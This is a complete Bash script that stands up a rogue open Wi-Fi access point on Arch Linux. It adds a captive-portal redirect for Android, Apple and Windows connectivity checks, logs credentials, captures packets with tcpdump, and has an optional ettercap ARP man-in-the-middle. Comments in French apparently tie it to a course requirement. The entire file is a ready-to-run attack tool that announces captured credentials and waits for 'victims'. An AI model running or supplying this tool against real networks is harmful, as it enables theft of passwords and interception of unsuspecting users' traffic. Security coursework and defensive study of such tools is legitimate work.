#!/bin/bash

# ROGUE AP - ARCH LINUX (FIXED)

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

INTERFACE=${1:-wlan1}
SSID=${2:-"Free_WiFi"}
CHANNEL=${3:-6}
INTERNET_IFACE=${4:-"enp6s0"}
USE_ETTERCAP=${5:-"no"}
GATEWAY="192.168.100.1"

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

echo -e "${CYAN}"
echo "╔════════════════════════════════════════════════════════════╗"
echo "║              ROGUE AP - ARCH LINUX                         ║"
echo "╚════════════════════════════════════════════════════════════╝"
echo -e "${NC}"

if [ "$EUID" -ne 0 ]; then
    echo -e "${RED}[!] Run as root: sudo $0 [interface] [ssid] [channel]${NC}"
    exit 1
fi

# Check interface
if ! iw dev 2>/dev/null | grep -q "$INTERFACE"; then
    echo -e "${RED}[!] Interface $INTERFACE not found${NC}"
    iw dev
    exit 1
fi

cleanup() {
    echo -e "\n${YELLOW}[*] Cleaning up...${NC}"
    killall hostapd dnsmasq nginx tcpdump ettercap 2>/dev/null
    iptables -F 2>/dev/null
    iptables -t nat -F 2>/dev/null
    echo 0 > /proc/sys/net/ipv4/ip_forward 2>/dev/null
    ip link set $INTERFACE down 2>/dev/null
    iw dev $INTERFACE set type managed 2>/dev/null
    ip addr flush dev $INTERFACE 2>/dev/null
    ip link set $INTERFACE up 2>/dev/null
    systemctl start NetworkManager 2>/dev/null &
    systemctl start systemd-resolved 2>/dev/null &
    echo -e "${GREEN}[+] Done.${NC}"
    exit 0
}
trap cleanup SIGINT SIGTERM EXIT

echo -e "${GREEN}[+] SSID: $SSID | Channel: $CHANNEL | Gateway: $GATEWAY | Internet: $INTERNET_IFACE${NC}\n"

# ============================================
# STOP CONFLICTS (with timeout)
# ============================================
echo -e "${YELLOW}[1/7] Stopping conflicts...${NC}"
timeout 3 systemctl stop NetworkManager 2>/dev/null &
timeout 3 systemctl stop systemd-resolved 2>/dev/null &
timeout 3 systemctl stop iwd 2>/dev/null &
wait
killall -9 wpa_supplicant hostapd dnsmasq nginx 2>/dev/null
sleep 1
echo -e "${GREEN}      Done${NC}"

# ============================================
# SETUP INTERFACE
# ============================================
echo -e "${YELLOW}[2/7] Setting up $INTERFACE...${NC}"
ip link set $INTERFACE down 2>/dev/null
iw dev $INTERFACE set type __ap 2>/dev/null
ip link set $INTERFACE up 2>/dev/null
ip addr flush dev $INTERFACE 2>/dev/null
ip addr add ${GATEWAY}/24 dev $INTERFACE 2>/dev/null
echo -e "${GREEN}      IP: $GATEWAY${NC}"

# ============================================
# HOSTAPD CONFIG
# ============================================
echo -e "${YELLOW}[3/7] Creating hostapd config...${NC}"
cat > /tmp/hostapd.conf << EOF
interface=$INTERFACE
driver=nl80211
ssid=$SSID
hw_mode=g
channel=$CHANNEL
wmm_enabled=0
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=0
EOF
echo -e "${GREEN}      Done${NC}"

# ============================================
# DNSMASQ CONFIG (avec vrai DNS pour Internet)
# ============================================
echo -e "${YELLOW}[4/7] Creating dnsmasq config...${NC}"
cat > /tmp/dnsmasq.conf << EOF
interface=$INTERFACE
bind-interfaces
dhcp-range=192.168.100.10,192.168.100.250,12h
dhcp-option=3,$GATEWAY
dhcp-option=6,$GATEWAY
log-queries
log-dhcp
listen-address=$GATEWAY
server=8.8.8.8
server=8.8.4.4
no-resolv
EOF
echo -e "${GREEN}      Done${NC}"

# ============================================
# IPTABLES (with Internet access)
# ============================================
echo -e "${YELLOW}[5/7] Setting up iptables...${NC}"
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -F
iptables -t nat -F

# NAT pour accès Internet via $INTERNET_IFACE
iptables -t nat -A POSTROUTING -o $INTERNET_IFACE -j MASQUERADE

# Forwarding bidirectionnel
iptables -A FORWARD -i $INTERFACE -o $INTERNET_IFACE -j ACCEPT
iptables -A FORWARD -i $INTERNET_IFACE -o $INTERFACE -m state --state RELATED,ESTABLISHED -j ACCEPT

echo -e "${GREEN}      NAT: $INTERFACE -> $INTERNET_IFACE${NC}"
echo -e "${GREEN}      Done${NC}"

# ============================================
# NGINX + PHP
# ============================================
echo -e "${YELLOW}[6/7] Starting web server...${NC}"

# Find PHP socket
PHP_SOCK=""
for sock in /run/php-fpm/php-fpm.sock /var/run/php-fpm.sock /run/php/php-fpm.sock; do
    if [ -S "$sock" ]; then
        PHP_SOCK="$sock"
        break
    fi
done

# Start PHP-FPM if not running
systemctl start php-fpm 2>/dev/null
sleep 1

# Recheck socket
if [ -z "$PHP_SOCK" ]; then
    for sock in /run/php-fpm/php-fpm.sock /var/run/php-fpm.sock /run/php/php-fpm.sock; do
        if [ -S "$sock" ]; then
            PHP_SOCK="$sock"
            break
        fi
    done
fi

if [ -z "$PHP_SOCK" ]; then
    echo -e "${RED}      PHP-FPM socket not found! Credentials won't save.${NC}"
    PHP_SOCK="/run/php-fpm/php-fpm.sock"
fi

# Setup portal
mkdir -p /var/www/portal /var/log/rogue_ap
cp -r "$SCRIPT_DIR/portal/"* /var/www/portal/ 2>/dev/null
chmod -R 755 /var/www/portal
chmod 777 /var/log/rogue_ap
touch /var/log/rogue_ap/credentials.log
chmod 666 /var/log/rogue_ap/credentials.log

# Nginx config
cat > /tmp/nginx.conf << NGINXCONF
worker_processes 1;
error_log /tmp/nginx_error.log;
pid /tmp/nginx.pid;
events { worker_connections 1024; }
http {
    include /etc/nginx/mime.types;
    default_type application/octet-stream;
    access_log /tmp/nginx_access.log;
    server {
        listen 80 default_server;
        server_name _;
        root /var/www/portal;
        index index.html index.php;
        
        # Android
        location /generate_204 { return 302 http://$GATEWAY/; }
        # Apple
        location /hotspot-detect.html { return 302 http://$GATEWAY/; }
        location /library/test/success.html { return 302 http://$GATEWAY/; }
        # Windows
        location /connecttest.txt { return 302 http://$GATEWAY/; }
        location /ncsi.txt { return 302 http://$GATEWAY/; }
        # Generic
        location /success.txt { return 302 http://$GATEWAY/; }
        location /canonical.html { return 302 http://$GATEWAY/; }
        location /redirect { return 302 http://$GATEWAY/; }
        location /hotspot { return 302 http://$GATEWAY/; }
        
        location ~ \.php\$ {
            fastcgi_pass unix:$PHP_SOCK;
            fastcgi_index index.php;
            fastcgi_param SCRIPT_FILENAME \$document_root\$fastcgi_script_name;
            include /etc/nginx/fastcgi_params;
        }
        location / { try_files \$uri \$uri/ /index.html; }
    }
}
NGINXCONF

nginx -c /tmp/nginx.conf 2>/dev/null
echo -e "${GREEN}      Done${NC}"

# ============================================
# START AP
# ============================================
echo -e "${YELLOW}[7/7] Starting Access Point...${NC}"

# Start dnsmasq
dnsmasq -C /tmp/dnsmasq.conf -x /tmp/dnsmasq.pid 2>/dev/null &
sleep 1

# Start hostapd
hostapd /tmp/hostapd.conf > /tmp/hostapd.log 2>&1 &
HOSTAPD_PID=$!
sleep 2

# Check if running
if ! kill -0 $HOSTAPD_PID 2>/dev/null; then
    echo -e "${RED}[!] hostapd failed!${NC}"
    cat /tmp/hostapd.log
    cleanup
    exit 1
fi

echo -e "${GREEN}      AP Started!${NC}"

# ============================================
# START TCPDUMP (Capture de paquets - Exigence cours)
# ============================================
CAPTURE_FILE="/var/log/rogue_ap/capture_$(date +%Y%m%d_%H%M%S).pcap"
tcpdump -i $INTERFACE -w "$CAPTURE_FILE" -q 2>/dev/null &
TCPDUMP_PID=$!
echo -e "${GREEN}[+] TCPDump actif: $CAPTURE_FILE${NC}"

# ============================================
# START ETTERCAP (MITM - Exigence cours)
# ============================================
ETTERCAP_LOG="/var/log/rogue_ap/ettercap_$(date +%Y%m%d_%H%M%S).log"
if [ "$USE_ETTERCAP" = "yes" ] || [ "$USE_ETTERCAP" = "ettercap" ]; then
    echo -e "${YELLOW}[*] Démarrage Ettercap (MITM)...${NC}"
    ettercap -T -i $INTERFACE -q -w "$ETTERCAP_LOG" -M arp:remote /192.168.100.0/24// 2>/dev/null &
    ETTERCAP_PID=$!
    echo -e "${GREEN}[+] Ettercap actif: $ETTERCAP_LOG${NC}"
fi

# ============================================
# RUNNING
# ============================================
echo ""
echo -e "${GREEN}╔════════════════════════════════════════════════════════════╗${NC}"
echo -e "${GREEN}║                 ROGUE AP RUNNING                           ║${NC}"
echo -e "${GREEN}╚════════════════════════════════════════════════════════════╝${NC}"
echo -e "${CYAN}    SSID:     $SSID${NC}"
echo -e "${CYAN}    Channel:  $CHANNEL${NC}"
echo -e "${CYAN}    Gateway:  $GATEWAY${NC}"
echo -e "${CYAN}    Internet: $INTERNET_IFACE (NAT actif)${NC}"
echo ""
echo -e "${YELLOW}    TCPDump:  $CAPTURE_FILE${NC}"
if [ "$USE_ETTERCAP" = "yes" ] || [ "$USE_ETTERCAP" = "ettercap" ]; then
    echo -e "${YELLOW}    Ettercap: $ETTERCAP_LOG${NC}"
fi
echo -e "${YELLOW}    Creds:    /var/log/rogue_ap/credentials.log${NC}"
echo -e "${RED}    Press Ctrl+C to stop${NC}"
echo ""
echo -e "${CYAN}[*] Victimes auront accès Internet + paquets capturés${NC}"
echo -e "${CYAN}[*] Waiting for victims...${NC}"
echo ""

# Monitor
LOG="/var/log/rogue_ap/credentials.log"
LAST_SIZE=0
while true; do
    if [ -f "$LOG" ]; then
        SIZE=$(stat -c%s "$LOG" 2>/dev/null || echo 0)
        if [ "$SIZE" -gt "$LAST_SIZE" ]; then
            echo ""
            echo -e "${GREEN}════════════════════════════════════════════════════${NC}"
            echo -e "${GREEN}[+] NEW CREDENTIALS CAPTURED!${NC}"
            echo -e "${GREEN}════════════════════════════════════════════════════${NC}"
            tail -15 "$LOG"
            echo ""
            LAST_SIZE=$SIZE
        fi
    fi
    sleep 2
done
